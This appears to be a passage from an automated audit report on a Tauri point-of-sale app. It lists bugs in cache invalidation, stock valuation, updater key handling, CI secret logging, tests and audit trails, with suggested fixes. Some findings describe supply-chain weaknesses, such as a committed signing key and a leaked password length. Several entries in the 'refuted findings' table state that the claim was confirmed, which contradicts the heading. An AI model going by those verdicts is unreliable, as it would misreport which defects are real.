> `convert_quotation` in src-tauri/src/commands/sales/quotation.rs:231 calls `deduct_stock_for_line(...)` for every copied line — converting is a real stock-committing sale. The frontend handler only invalidates ["dashboard"]. Concrete: quotation QTN-7 for 10 L of Asian Apcolite exists; Items page currently cached at 12 L (fetched <30 s ago, default staleTime is 30_000 in src/lib/query/queryClient.ts:36). Cashier clicks Convert in the recent-sales strip (SalesPage.tsx:744). DB stock drops to 2 L. Cashier switches to the Items tab: the list query key ["list","cmd_list_items_paged",{…}] was never invalidated and its data is still fresh, so React Query serves the cache — the screen shows 12 L. The stock-health strip (["list-metrics","stock_health_summary"]) and the Sales list (["list","cmd_list_sales_paged",…], which does not contain the new bill) are stale for the same reason. Every other stock-moving path in the app calls `invalidateStockViews`; this one is the sole omission.

**Evidence**

```
      .then((newId) => {
        toast.success(`Quotation ${sale.no} → Bill #${newId}`);
        void refreshRecent();
        void queryClient.invalidateQueries({ queryKey: ["dashboard"] });
      })
```

**Suggested fix**

Replace the raw invalidate with the same trio the create path uses: `void invalidateStockViews(queryClient); void invalidateList(queryClient, "cmd_list_sales_paged"); void invalidateListMetrics(queryClient, "cmd_sales_period_summary");` (both helpers are already imported at SalesPage.tsx:39).


### L35. "Adjust stock & print label" returns before the invalidation, leaving every stock view stale

- **Where:** `src/domain/items/ItemList.tsx:488`
- **Dimension:** state
- **Severity:** low *(raised as high, corrected by impact review)*

**Failure scenario**

> `handleStockAdjust(print)` has already committed the movement by line 471 — `createInward(req)` at 463 for an add, `adjustStock({...})` at 465 for a reduce. When the stocker uses the print variant (`print === true` and the item has a barcode), the handler seeds the label batch, navigates to #/barcodes and `return`s at line 490, skipping `invalidateStockViews(queryClient)` at 496 entirely. Concrete: item SKU-114 shows 4 L, stocker adds 50 L and clicks "Save & print label". DB balance becomes 54 L. The app jumps to Barcodes; the stocker prints, clicks back to Items within 30 s — the row still reads 4 L and the low-stock pill is still red, because ["list","cmd_list_items_paged",…] and ["list-metrics","stock_health_summary"] were never marked stale. The non-print branch of the same handler does invalidate, so the two buttons behave differently.

**Evidence**

```
        useLabelBatchSeed.getState().setSeed(rows, `Item ${stockAdjustItem.sku_code ?? stockAdjustItem.name}`);
        setHash("#/barcodes");
        return;
      }
      setStockAdjustItem(null);
      setStockAdjustQty("");
      setStockAdjustDir("add");
      void stockHealth.refetch();
      void invalidateStockViews(queryClient);
```

**Suggested fix**

Move `void stockHealth.refetch(); void invalidateStockViews(queryClient);` above the `if (print && stockAdjustItem.barcode)` block at line 473, so both branches run it.


### L36. Saving an FBill edit performs no cache invalidation at all — the Sales list keeps showing the pre-edit total

- **Where:** `src/pos/sales/SalesPage.tsx:181`
- **Dimension:** state
- **Severity:** low *(raised as high, corrected by impact review)*

**Failure scenario**

> `edit_fbill` (src-tauri/src/commands/sales/edit.rs:95-146) rewrites `sales.subtotal/bill_discount/total/paid_amount` and replaces every `sale_items` and `sale_payments` row. The frontend success handler invalidates nothing. Concrete: from the Sales list, "Convert to FBill" (SalesListPage.tsx:212-219) invalidates the list and navigates to #/sales/edit/<newId> — so ["list","cmd_list_sales_paged",…] was refetched seconds ago and is fresh. The user changes the FBill total from ₹1,000 to ₹5,000 and saves; `onExit()` returns to the Sales list, whose query is still within the 30 s staleTime → no refetch → the row shows Total ₹1,000 and Paid ₹1,000 for a bill the DB now records at ₹5,000. The period-summary tile above it is wrong by the same amount.

**Evidence**

```
        .then(() => {
          toast.success("FBill updated");
          resetDraft();
          resetDirty();
          onExit();
        })
```

**Suggested fix**

In the `editSale(...).then(...)` branch add `void invalidateList(queryClient, "cmd_list_sales_paged"); void invalidateListMetrics(queryClient, "cmd_sales_period_summary"); void queryClient.invalidateQueries({ queryKey: ["dashboard"] });` (via the helpers already imported at line 39) before `onExit()`.


### L37. The `*_period_summary` money tiles are never invalidated by the mutations that change them

- **Where:** `src/pos/sales/SalesPage.tsx:211`
- **Dimension:** state
- **Severity:** low *(raised as high, corrected by impact review)*

**Failure scenario**

> Across src/ there are exactly three `invalidateListMetrics` targets: "cmd_formula_metrics", "cmd_sales_period_summary" (only from SalesListPage.tsx:218, the convert-to-FBill action) and "stock_health_summary". The period-summary queries at SalesListPage.tsx:86, InwardListPage.tsx:34 and ReturnListPage.tsx:33 are otherwise never invalidated, and `invalidateStockViews` (src/lib/query/invalidateList.ts:16-22) does not cover the ["list-metrics", …] prefix for them. Concrete: Sales list tile reads "Period total ₹12,000" (fetched t=0). Cashier opens New Sale, saves a ₹3,000 final bill, returns to the Sales list at t≈15 s. The row list *was* invalidated so the new ₹3,000 bill appears in the table, but the tile above it still reads ₹12,000 — two numbers on one screen that cannot both be true. Same on Inward (`cmd_purchase_period_summary` after InwardPage.tsx:201-202) and on Returns (`cmd_sale_returns_period_summary` after ReturnPage.tsx:336-338, which reverses money).

**Evidence**

```
          void invalidateStockViews(queryClient);
          void invalidateList(queryClient, "cmd_list_sales_paged");
```

**Suggested fix**

Add `invalidateListMetrics(queryClient, "cmd_sales_period_summary")` to the createSale/editSale/convert handlers, `"cmd_purchase_period_summary"` to InwardPage.submit, and `"cmd_sale_returns_period_summary"` + `"cmd_sales_period_summary"` to ReturnPage.submit.


### L38. Boot prefetches 5,000 items plus all customers and vendors into query keys nothing ever reads

- **Where:** `src/App.tsx:256`
- **Dimension:** state
- **Severity:** low *(raised as medium, corrected by impact review)*

**Failure scenario**

> Grepping src/ for these keys finds no consumer: the only other hits for ["items"]/["customers"]/["vendors"] are unrelated string literals (nav ids, quick-action ids) and the dev-warning comment in src/lib/query/queryClient.ts:50 that already names them as known dead keys. Every list page instead reads ["list", "cmd_list_items_paged", {…}] / ["list", "cmd_list_customers_paged", {…}] via `useServerListQuery`. Concrete: on every unlock (the effect is keyed on `phase`, so also after every lock/unlock cycle — a shared counter machine locks often), the app issues an IPC call that decrypts and serialises up to 5,000 item rows plus the full customer and vendor tables, holds them in the cache for the 5-minute gcTime, and no component ever reads a byte. It is pure boot latency and memory on the exact transition where the cashier is waiting to ring up a customer. The comment's premise — "warm the umbrella invalidation caches" — is false; nothing invalidates or reads these keys.

**Evidence**

```
      // ponytail: warm the umbrella invalidation caches so first paint is instant.
      // Errors swallowed — individual pages re-fetch on mount if these fail.
      void queryClient.prefetchQuery({ queryKey: ["items"], queryFn: () => listItems({ limit: 5000 }) });
      void queryClient.prefetchQuery({ queryKey: ["customers"], queryFn: () => listCustomers() });
      void queryClient.prefetchQuery({ queryKey: ["vendors"], queryFn: () => listVendors() });
```

**Suggested fix**

Delete lines 256-260.


### L39. The stock-health summary is cached under two unrelated keys, and item mutations refresh only one of them

- **Where:** `src/domain/items/ItemList.tsx:103`
- **Dimension:** state
- **Severity:** low *(raised as medium, corrected by impact review)*

**Failure scenario**

> The same server value is cached again at src/shell/routes/dashboard/InventoryTab.tsx:47-52 as `useQuery({ queryKey: ["dashboard", "stockHealth"], queryFn: () => stockHealthSummary(), … })`. Two cache entries for one datum means every writer must remember both prefixes, and three ItemList writers remember only one: `handleSaved` (238-239), `handleArchive` (246-247) and `handleBulkArchive` (286-287) each call `invalidateList("cmd_list_items_paged")` + `invalidateListMetrics("stock_health_summary")` and never `["dashboard"]`. Concrete: owner edits an item's `min_stock` from 5 to 50, pushing it below threshold. The Items page low-stock count updates; the Dashboard → Inventory health tile keeps the old count until its 32 s `refetchInterval` (InventoryTab.tsx:35) happens to fire. `invalidateStockViews` only papers over this by invalidating the whole ["dashboard"] umbrella; any writer that forgets the umbrella silently desynchronises the two copies.

**Evidence**

```
  const stockHealth = useQuery({
    queryKey: ["list-metrics", "stock_health_summary"],
    queryFn: listStockHealthSummary,
  });
```

**Suggested fix**

Have InventoryTab read the same key as ItemList — `["list-metrics", "stock_health_summary"]` — so one invalidation reaches both, and drop the duplicate ["dashboard", "stockHealth"] entry.


### L40. inventory_turnover excludes negative balances from stock value, so it overstates inventory exactly when the ledger is broken and silently disagrees with stock_report

- **Where:** `src-tauri/src/commands/reports.rs:1021`
- **Dimension:** stock
- **Severity:** low *(raised as high, corrected by impact review)*

**Failure scenario**

> In the state produced by finding #1 — Shop (item,1) = -10, Godown (item,2) = +100, cost Rs.400/L — the true on-hand is 90 L worth Rs.36,000. `cmd_inventory_turnover` filters `sb.qty > 0`, sees only the +100 row, and reports Rs.40,000 of stock value on the dashboard. `stock_report.by_group` on the very same data sums -10 + 100 = 90 and reports Rs.36,000 at retail. The owner sees two numbers from two screens that cannot both be right, and the one used for the turnover ratio is always the inflated one. Because `stock_balances` has no CHECK against negative qty (schema_final.sql:407-415), this divergence grows silently with every mislocated sale.

**Evidence**

```
// reports.rs:1021-1026 — negatives dropped
"SELECT CAST(COALESCE(SUM(sb.qty * i.cost_paise), 0) AS INTEGER)
 FROM stock_balances sb
 JOIN items i ON sb.item_id = i.id
 WHERE sb.qty > 0"

// reports.rs:198-204 — the other report sums everything, negatives included
"SELECT ... COALESCE(SUM(sb.qty), 0) AS qty,
        COALESCE(CAST(SUM(sb.qty * i.retail_price_paise) AS INTEGER), 0) AS value
 FROM stock_balances sb ...
 GROUP BY grp"
```

**Suggested fix**

Drop the `WHERE sb.qty > 0` filter so valuation sums the same rows `stock_report` does, and surface negatives instead of hiding them — e.g. add a `negative_balance_rows` count to `InventoryTurnoverReport` and show it as a reconciliation warning.


### L41. The live updater trust anchor is an invisible GitHub secret; tauri.conf.json's `pubkey` is decorative and disagrees with the committed keypair

- **Where:** `src-tauri/src/lib.rs:190`
- **Dimension:** supply
- **Severity:** low *(raised as high, corrected by impact review)*

**Failure scenario**

> Two concrete harms. (a) Incident response reaches the wrong verdict: responding to finding #1, an engineer opens tauri.conf.json, reads FBD4225D4ED090D3, sees the committed key is CB9DEF1F2B283EB2, and closes the ticket as "leaked key is not the active anchor." That conclusion is unsupported — shipped binaries verify against `secrets.TAURI_UPDATER_PUBKEY`, whose value is not in the repo, so nothing here rules out that the CI secret IS CB9DEF1F2B283EB2, i.e. that the plaintext key in git signs production updates today. (b) Rotation silently no-ops: SELF_UPDATE.md:122 says step 3 of rotation is "Update `TAURI_UPDATER_PUBKEY` for local builds", and tauri.conf.json is the obvious-looking place, but editing that field changes nothing about what a released binary trusts — the old anchor keeps accepting updates signed by the old (leaked) key.

**Evidence**

```
src-tauri/src/lib.rs:189-193
        .plugin(
            tauri_plugin_updater::Builder::new()
                .pubkey(env!("TAURI_UPDATER_PUBKEY"))
                .build(),
        )

tauri-plugin-updater-2.10.1/src/updater.rs:253-256 — the builder value REPLACES the config value:
    pub fn pubkey<S: Into<String>>(mut self, pubkey: S) -> Self {
        self.config.pubkey = pubkey.into();
        self
    }

src-tauri/tauri.conf.json:34 (never reaches verify_signature):
```

**Suggested fix**

Delete the `pubkey` field from src-tauri/tauri.conf.json:34 so there is exactly one anchor and no decoy, and record the fingerprint of the live key in SELF_UPDATE.md's "Key Rotation Log" (line 258) on every rotation so the anchor is auditable from the repo. Then determine out-of-band whether secrets.TAURI_UPDATER_PUBKEY currently equals CB9DEF1F2B283EB2 — until that is answered, the committed key must be treated as live.


### L42. CI prints the exact character length of the signing key's password into the public Actions log

- **Where:** `.github/workflows/ci.yml:278`
- **Dimension:** supply
- **Severity:** low *(raised as medium, corrected by impact review)*

**Failure scenario**

> GitHub's log scrubber masks literal secret values; it cannot mask a number computed from one. `${#VAR}` is ordinary shell arithmetic, so every tag push writes a line like `secret byte-lengths: key=318 pw=14 pub=152` to the workflow log, which is world-readable on a public repo and retained for 90 days. An attacker reading it learns the password's exact length for free, which removes the largest unknown from an offline attack against the scrypt-wrapped key (and, if the maintainer has since fixed finding #2, that password is the only thing standing between a stolen TAURI_SIGNING_PRIVATE_KEY and signing capability). The same line also confirms whether the secrets are populated at all, which is reconnaissance for timing an attack at a release.

**Evidence**

```
      - name: Verify updater secrets decrypt before build (non-Windows, tag pushes only)
        env:
          TAURI_SIGNING_PRIVATE_KEY: ${{ secrets.TAURI_SIGNING_PRIVATE_KEY }}
          TAURI_SIGNING_PRIVATE_KEY_PASSWORD: ${{ secrets.TAURI_SIGNING_PRIVATE_KEY_PASSWORD }}
          TAURI_UPDATER_PUBKEY: ${{ secrets.TAURI_UPDATER_PUBKEY }}
        run: |
          set -euo pipefail
          ...
          echo "secret byte-lengths: key=${#TAURI_SIGNING_PRIVATE_KEY} pw=${#TAURI_SIGNING_PRIVATE_KEY_PASSWORD} pub=${#TAURI_UPDATER_PUBKEY}"
```

**Suggested fix**

Delete the `pw=` term. If a populated/empty check is genuinely wanted, emit a boolean instead: `echo "pw set: $([ -n \"$TAURI_SIGNING_PRIVATE_KEY_PASSWORD\" ] && echo yes || echo no)"`. The `minisign -S` / `minisign -V` probe at lines 287-296 already proves the secrets are usable, so the length line adds nothing the step does not already establish.


### L43. line_value — the authoritative paise computation — is never tested with a fractional qty, so a rounding regression passes the entire Rust suite

- **Where:** `src-tauri/src/commands/sales/helpers.rs:177`
- **Dimension:** tests
- **Severity:** low *(raised as critical, corrected by impact review)*

**Failure scenario**

> Every input that reaches `line_value` in a test is an integral qty: `line(2.0, 1500, 100)`, `line(1.0, 100, 200)`, `line(1.0, 1000, 0)`, `line(2.0, 500, 0)` (mod.rs:65-80) and `item_line(id, 10.0|5.0|3.0|2.0|1.0, 10_000)` in the integration fixture (src-tauri/tests/rust/common.rs:236, used by sales.rs and returns.rs). All of those are exact f64 products of small integers. Delete the `.round()` so the expression truncates — `(line.qty * line.price as f64) as i64` — and 100% of the Rust suite stays green, while a shop selling 1.5 mtr of trim at ₹33.33 persists 4999 paise instead of 5000, losing up to 99 paise on every fractional line and on every sale that contains one. The frontend mirror is better covered than the authority it mirrors: tests/frontend/useSaleDraft.test.ts:82 already pins `round(1.5 * 3333) = 5000`, so a Rust-only truncation regression would also make the on-screen total disagree with the stored bill with no test failing.

**Evidence**

```
pub fn line_value(line: &CartLine) -> i64 {
    let raw = (line.qty * line.price as f64).round() as i64 - line.line_discount;
    raw.max(0)
}
```

**Suggested fix**

Add fractional cases to the mod.rs test block — `line(1.5, 3333, 0) == 5000`, `line(0.333, 10_000, 0) == 3330`, `line(2.5, 999, 0) == 2498` — and one integration case in sales.rs that finalizes a sale with a fractional-qty line and asserts `sale_total` equals the same value.


### L44. Every ACL test runs with last_activity = 0, which makes the session idle-expiry branch unreachable

- **Where:** `src-tauri/src/security/ipc_auth.rs:944`
- **Dimension:** tests
- **Severity:** low *(raised as high, corrected by impact review)*

**Failure scenario**

> `make_state` is the sole constructor used by all ~25 tests in the ipc_auth test module, and it hard-codes `last_activity = 0`. The guard is `last > 0 && ...`, so the timeout branch is dead in every single one of them, and no test anywhere in the repo writes `last_activity` (grep for `last_activity` in ipc_auth.rs returns only :942, :1019 and :1046). Concretely: invert the comparison to `now.saturating_sub(last) < SESSION_TIMEOUT_SECS` and the whole suite stays green while every command is denied the moment the window is first focused (install() stores `now_unix()` at :1019), locking the cashier out of the till; or delete the branch entirely and an unattended shop machine stays authenticated indefinitely — the staff-share-one-machine threat this guard exists for. This is the only enforcement gap in an otherwise thorough ACL suite (inactive-user denial, no-session denial, default-deny and the commands.toml drift check are all properly covered).

**Evidence**

```
    // Idle timeout — clear session if idle too long.
    let last = state.last_activity.load(Ordering::Relaxed);
    let now = now_unix();
    if last > 0 && now.saturating_sub(last) > SESSION_TIMEOUT_SECS {
        ...
        *session = None;
        return Err(AppError::Unauthorized("session expired due to inactivity".into()));
    }

// ...and the only state builder in the test module, ipc_auth.rs:1046:
            last_activity: Arc::new(std::sync::atomic::AtomicU64::new(0)),
```

**Suggested fix**

Add two tests that set `state.last_activity.store(now_unix() - SESSION_TIMEOUT_SECS - 1, Ordering::Relaxed)` and assert `authorize("cmd_create_sale", &state)` errs AND that `*state.session.lock()` is now `None`; plus a counterpart at `SESSION_TIMEOUT_SECS - 1` asserting it still succeeds.


### L45. Owner day-reopen hard-deletes the day_close row, destroying the cash-count audit trail

- **Where:** `src-tauri/src/commands/day_close.rs:410`
- **Dimension:** time
- **Severity:** low *(raised as critical, corrected by impact review)*
- **Corroborated:** DUP-REOPEN — money + errors + time all flagged day-reopen losing the audit row

**Failure scenario**

> The domain invariant is "Reopen is owner-only and audited", and schema_final.sql's stated axiom is "Soft-delete only — every entity has is_active". `cmd_admin_reopen_day` (day_close.rs:926) is only `ipc_auth::authorize_err(...)` followed by this bare DELETE — it writes no audit record, and `grep -n "CREATE TABLE audit" src-tauri/src/db/schema_final.sql` returns nothing, so no audit table exists to write to. Concretely: 2026-09-21 closes with `actual_cash_paise` = ₹9,500 against `closing_cash_paise` = ₹10,000, i.e. `variance_paise` = −₹500. The owner reopens the day; the row with that −₹500 is gone from the database with no trace that it ever existed. The owner re-closes with counted cash ₹10,000 and the shortage is erased. There is no way afterwards to tell a clean day from a covered-up ₹500 shortage.

**Evidence**

```
pub fn admin_reopen(db: &Db, id: i64) -> Result<bool, DayCloseError> {
    db.with_conn(|c| -> Result<bool, DayCloseError> {
        let n = c.execute("DELETE FROM day_close WHERE id = ?1", params![id])?;
        Ok(n > 0)
    })
}
```

**Suggested fix**

Do not DELETE. Add `reopened_at INTEGER` / `reopened_by INTEGER` / `reopen_reason TEXT` to `day_close`, have `admin_reopen` stamp them (leaving the original counted/variance figures intact), and make the uniqueness checks in `trigger_day_close` (day_close.rs:443) and `trigger_day_close_shop` (day_close.rs:539) ignore rows where `reopened_at IS NOT NULL`.


### L46. Receivable aging compares a UTC instant against a local calendar date, so buckets flip by time of day

- **Where:** `src-tauri/src/commands/reports.rs:1087`
- **Dimension:** time
- **Severity:** low *(raised as medium, corrected by impact review)*

**Failure scenario**

> `oldest_unpaid_date` is `MIN(s2.date)`, and `sales.date` is a LOCAL calendar day (written from `today()` = `chrono::Local::now().format("%Y-%m-%d")` at sales/helpers.rs:361, or from the browser's `todayLocalYyyymmdd()`). `julianday('2026-08-21')` is midnight UTC; `julianday('now')` is the current UTC instant. In IST (UTC+5:30) the two are offset by 5.5 hours, and the CAST truncates toward zero. Concretely, a customer's oldest unpaid bill is dated '2026-08-21' and the owner opens the dashboard on 2026-09-21: at 10:00 IST (04:30 UTC) the difference is 31.19 → 31 → bucket_31_60; at 02:00 IST (2026-09-20 20:30 UTC) the same invoice yields 30.85 → 30 → bucket_0_30. The same receivable moves between the "current" and "overdue" buckets depending on what time of day the owner looks, with no data change.

**Evidence**

```
                        ELSE CAST(julianday('now') - julianday(oldest_unpaid_date) AS INTEGER)
```

**Suggested fix**

Compare like with like: `CAST(julianday(date('now','localtime')) - julianday(oldest_unpaid_date) AS INTEGER)`, which makes both sides local midnight and gives a whole number of calendar days.


---

## Refuted findings (not defects)

These were raised by an auditor and then dropped when a verifier traced the actual call path. Listed so the same ground is not re-covered.

| Dimension | Raised as | Claim | Why it was dropped |
|---|---|---|---|
| txn | critical | restore swaps the database file out from under the still-open connection and never reopens it | The quoted evidence is verbatim-accurate (src-tauri/src/commands/backup.rs:372-403) and every sub-claim about connection lifetime is true — `Db` really does hold a persistent `Mutex<Connection>` (src-tauri/src/db/mod.rs: |
| supply | critical | minisign.key is a real, PASSWORD-LESS Ed25519 signing key tracked at HEAD in a repo that must be public | I attempted to refute this and could not. Every cited byte reproduces exactly, and I found no upstream guard that makes the stated scenario unreachable. VERIFIED FACTS (independently reproduced, not taken from the claim) |
| backup | critical | `restore_into_first_launch` deletes the live DB and the keystore before it has decrypted anything — a wrong passphrase d | The cited lines exist verbatim (src-tauri/src/commands/backup.rs:423-432) and the wipe-before-decrypt ordering is real, but an upstream guard makes both claimed outcomes unreachable, and the guard sits *above* the wipe.  |
| backup | critical | Restore installs a file that is never SQLCipher-keyed at the live DB path, which `Db::open` always opens with `PRAGMA ke | The cited evidence is quoted accurately (snapshot.rs:37-41 does open the destination bare), and the rest of the chain is exactly as described — `restore` (src-tauri/src/commands/backup.rs:372-400) does `decrypt_and_verif |
| tests | critical | edit_fbill — the only post-creation money-rewrite path — has zero coverage past its first validation guard | Traced end to end and could not refute it. The quoted closure exists verbatim at src-tauri/src/commands/sales/edit.rs:74-119 (claim's line numbers off by ~2; validate_payment_modes is at :46, not :45). The single existin |
| txn | high | admin_reopen hard-DELETEs the day_close row, destroying the counted cash and variance with no audit record | The cited evidence appears verbatim at src-tauri/src/commands/day_close.rs:409-415, and every link in the chain holds. cmd_admin_reopen_day (day_close.rs:925-934) does exactly three things: ipc_auth::authorize_err, unloc |
| schema | high | M-INLINE-001 emits `ALTER TABLE … ALTER COLUMN … DROP NOT NULL`, which is not valid SQLite — the migration can only ever | The cited code appears verbatim at src-tauri/src/db/mod.rs:112-123, and the claim that SQLite rejects `ALTER TABLE ... ALTER COLUMN ... DROP NOT NULL` is correct. But the claimed mechanism — that this crashes `Db::open`  |
| sql | high | Sales list ORDER BY date cannot use any index — 566 ms for page 1 at 60k sales; the two indexes meant to serve it are pa | The dead-index mechanism is real but both load-bearing assertions of the claim are false: the described entry point is unreachable, and the 566 ms figure is off by ~50x. 1. UNREACHABLE DEFAULT. The claim says "a cashier  |
| crypto | high | backup-before-wipe can never snapshot an encrypted DB; the wipe proceeds with no recoverable envelope | Traced end to end; no upstream guard, type constraint, or test blocks it. (1) Evidence is verbatim at lockout.rs:228-234. (2) The live DB is genuinely SQLCipher-encrypted: recovery.rs:86 random_dek() -> recovery.rs:115 D |
| pde | high | Duress PIN announces the decoy scheme to the coercer in plain English, after already firing the wipe | The quoted evidence is verbatim-accurate and the wipe-before-check ordering is real, but the claimed HARM — "an error string that is rendered to the person standing over them" — is unreachable. The inner String of AppErr |
| supply | high | SELF_UPDATE.md sends users to a different GitHub org for a manual installer download, then tells them to click past Smar | The cited evidence appears verbatim, and there is no guard because there is no call path to guard. `docs/SELF_UPDATE.md:219` reads exactly `1. Open https://github.com/tinyhumansai/paintkiduakan/releases/tag/v0.1.38`, and |
| panics | high | cmd_create_printer / cmd_update_printer hit unreachable!() inside the transaction because validate() lowercases use_case | Traced end to end; the mechanism holds and no upstream guard blocks it. Evidence is verbatim: validate() (src-tauri/src/commands/printers.rs:49-50) lowercases into a local `use_case` and checks THAT against ALLOWED_USE_C |
| errors | high | Session log is deleted, not rotated, once it exceeds 40 KB — tauri-plugin-log's defaults are never overridden | Traced end to end; the mechanism holds exactly as claimed. (1) src-tauri/src/lib.rs:134-161 matches the quoted evidence verbatim, and grep over src-tauri/src and src finds zero calls to .max_file_size() or .rotation_stra |
| react | high | Editing a sale autosaves it into the shared "sale" draft, so "Open draft" later loads someone else's bill as a new sale | The first half of the claim is real, but the chain breaks at the step that produces the harm. `useAutosave("sale", draftData)` is indeed unconditional (src/pos/sales/useSaleDraft.ts:126-127, quoted evidence matches verba |
| routing | high | A query string on an edit hash collapses the id to the sentinel 0, so a screen labelled "Edit FBill" silently CREATES a  | Every cited line is present verbatim and the mechanism traces end to end with no upstream guard. src/App.tsx:179 strips the query string before classifying the sub-route, so #/sales/edit/12?print=1 resolves to "edit"; th |
| routing | high | Mounting on a legacy hash aborts bootstrap forever and renders the full app shell with no authenticated session | Traced end to end; every cited line appears verbatim at the cited location in /Users/lucif3rhun1/Windows/Files/Scripts/PaintKiDukaan/src/App.tsx and no upstream guard breaks the chain. 1. App.tsx:206-214 `applyHashRedire |
| routing | high | Mounting on #/items/barcodes never registers the hashchange listener, freezing every sub-route and Back/Forward for the  | The quoted code is verbatim correct and the mechanism is real in isolation, but the entry state it requires cannot occur in either build mode, so the claimed session-wide freeze is unreachable. Mechanism (verified, as qu |
| ux | high | Sales "Discard" deletes a draft key that never existed, so the discarded cart survives and is offered back | The cited evidence is accurate — `SalesPage.tsx:342` calls `deleteDraft(`sale-${kind}`)` while `useSaleDraft.ts:126-127` autosaves under the bare key `"sale"`, and `cmd_delete_draft` (`src-tauri/src/commands/drafts.rs:13 |
| backup | high | Restore swaps the DB file under an open connection and leaves the previous WAL sidecar next to it | The claimed scenario is unreachable because `restore` never swaps the live database — it swaps a filename that does not exist on disk. The quoted `atomic_swap` code is accurate (src-tauri/src/backup.rs:424-440), and the  |
| time | high | One cashier closing the day clears the "day close overdue" alert for every other cashier | The quoted code is verbatim-accurate, but the scenario is unreachable: no cashier can ever close a day, and only one owner can ever exist, so there is never a state where user A has a day_close row while user B's genuine |
| time | high | A backdated return debits a day that is already closed, and is invisible in the list for that day | The cited code is quoted accurately (day_close.rs:242-251 filters `sr.date = ?2`; return_sale.rs:179 is `let logical_date = payload.date.unwrap_or_else(today);`; sales/list.rs:131-143 filters `sr.created_at` while list.r |
| tests | high | Return against a partially-paid sale — the one case that exercises both the cash cap and the paid_amount clamp — has no  | The claim's decisive assertion — that mutating `paid_amount = MAX(0, paid_amount - cash_share_paise)` to subtract `refund_total` instead makes "nothing fail" — is false. The claim surveyed only `src-tauri/tests/rust/retu |
| tests | high | admin_reopen — the owner-only day unlock — has zero tests, including the reopen-then-reclose money restatement | The cited evidence is verbatim at `src-tauri/src/commands/day_close.rs:409-416` — `admin_reopen` is a bare `DELETE FROM day_close WHERE id = ?1` with no audit write and no role check of its own. `grep -rn "admin_reopen(" |
| stock | medium | adjust_stock enforces its negative-stock guard per location but returns new_qty as the cross-location total, so the UI r | The cited code is quoted accurately — the guard at purchases.rs:474-479 is per-location and the new_qty query at purchases.rs:500-506 sums across all locations — but the claimed harm is unreachable because no consumer ev |
| stock | medium | A multi-location inward stamps the purchase header with only the first line's location, so the purchase document and the | The quoted lines are real (purchases.rs:357 takes `req.lines[0].location_id`, :398-403 stores it on the header, :413-423 writes each movement at its own line location), but both halves of the claimed harm fail when trace |
| txn | medium | The whole inline migration chain runs before busy_timeout and foreign_keys are set on the connection | The cited evidence is verbatim-accurate — `Self::run_inline_migrations(&conn)?;` is at src-tauri/src/db/mod.rs:79 and the `busy_timeout`/`journal_mode`/`foreign_keys` batch is at lines 82-92, so the migration chain does  |
| txn | medium | A pre-final-schema database is wiped on first open and the rescue copy has no restore path in the app | The cited code exists verbatim (db/mod.rs:68-76, backup_before_wipe at 1339-1362, wipe_schema at 1627) and the no-restore-path limb is true (only the writer exists; restore/restore_into_first_launch/test_restore all gate |
| txn | medium | The backup snapshot opens a second connection to the live database with no busy_timeout | The quoted code is verbatim-accurate and the lock-drop is real (`src-tauri/src/commands/backup.rs:270-280` scopes the `state.db.lock()` guard to reading the DEK, then calls `snapshot_via_backup_api` at :280 with the guar |
| schema | medium | migrate_text_timestamps_to_ms validates the copy list in one direction only — a column in the list but missing from the  | The cited code is quoted accurately — the guard at src-tauri/src/db/mod.rs:1543-1557 really does check live-column -> list only, and the copy at :1592/:1602 is built from the hardcoded `cols` unconditionally. But the cla |
| sql | medium | Inward-history list loads purchase lines one query per row inside the result loop — up to 500 extra queries | The quoted code at purchases.rs:195-215 and 306-315 is verbatim accurate and an N+1 does exist inside `list()`, but the claimed scenario fails on all three of its load-bearing specifics. (1) Wrong entry point. The Inward |
| sql | medium | Sales-report subgroup page runs a full GROUP BY scan of `sales` twice per page load, and silently reports total = 0 if t | The cited SQL is verbatim accurate (/Users/lucif3rhun1/Windows/Files/Scripts/PaintKiDukaan/src-tauri/src/commands/reports.rs:1137-1218: the derived-table COUNT with GROUP BY, the `.unwrap_or(0)`, and the rows query repea |
| pde | medium | The decoy DEK is wrapped under the empty passphrase, so the sidecar tells an examiner which key pair is the decoy withou | The cited code is real (pde.rs:124-128, :187-191 wrap dek_decoy under Argon2id("", rec_salt); pde.rs:315-316, :348-349 unwrap with ""), and the real row genuinely differs because recovery.rs:69-71 enforces a >=12-char se |
| ipc | medium | Capability grants the webview process:exit/restart, tray and menu APIs the frontend never imports, letting renderer code | The quoted evidence is verbatim accurate and the capability over-grant is real, but every load-bearing mechanism in the claim fails when traced. (1) There is no ACL boundary to bypass. cmd_quit_app's min_role is Role::St |
| ipc | medium | Window focus resets the 30-minute idle timeout with no authentication, so an unattended owner session never expires on a | The quoted focus handler exists verbatim at src-tauri/src/security/ipc_auth.rs:1010-1022, but it is never registered on the running app, so the mechanism does not hold. `ipc_auth::install` has exactly one caller in the c |
| errors | medium | Bootstrap success and failure are reported only via console.log/console.error, so the most common "app won't open" failu | The four console lines appear in App.tsx exactly as quoted, but the claimed mechanism fails at its core premise: "Nothing in this file routes console to logFrontend" is true of the file and irrelevant, because the routin |
| errors | medium | deleteDraft failure is swallowed after a sale is finalized, leaving a phantom draft of an already-billed cart with no er | The quoted code is accurate (useAutosave.ts:104-114 swallows deleteDraft, SalesPage.tsx:213 calls `void resetDraft()`), but the harm chain breaks at "the row is still in the DB … getDraft('sale') returns it [the billed c |
| perf | medium | All security startup probes run synchronously inside `setup` before the window is shown | The cited evidence line exists (lib.rs:274) and the window is genuinely hidden until lib.rs:321 (tauri.conf.json:24 sets "visible": false), but the claimed cost mechanism is unreachable in every shipped build. security:: |
| arch | medium | VendorOutstanding has two incompatible Rust shapes and three incompatible TypeScript shapes; the file that exists to eli | The structural observation is accurate but the mechanism does not hold. Three independent reasons. (1) The named harm is impossible even under the claim's own hypothetical: VendorDetail.tsx never reads `outstanding.name` |
| arch | medium | src/lib/types.ts declares the ItemSearchHit interface twice in the same file; TypeScript declaration merging hides it un | The structural observation is real — `src/lib/types.ts` does declare `ItemSearchHit` at both line 260 and line 581, `diff` of lines 260-272 vs 581-593 confirms they are byte-identical, and a third copy sits at `src/pos/t |
| arch | medium | Three pages re-implement the shared Field component with the error and hint slots stripped out, so validation errors on  | The quoted snippets exist verbatim, but the claimed consequence — "validation errors on those forms are unannounced plain text" — does not hold on the real error path for two of the three pages, including the file the ta |
| schema | low | schema_final.sql's sale_items rebuild collapses every unit_type to 'pcs' via a CASE whose two branches are identical | The quoted SQL is real and the CASE genuinely has two identical branches, but every part of the "it is live" mechanism fails when traced. (1) The named counter-example is backwards: `db_migration_roundtrip.rs:40` is the  |
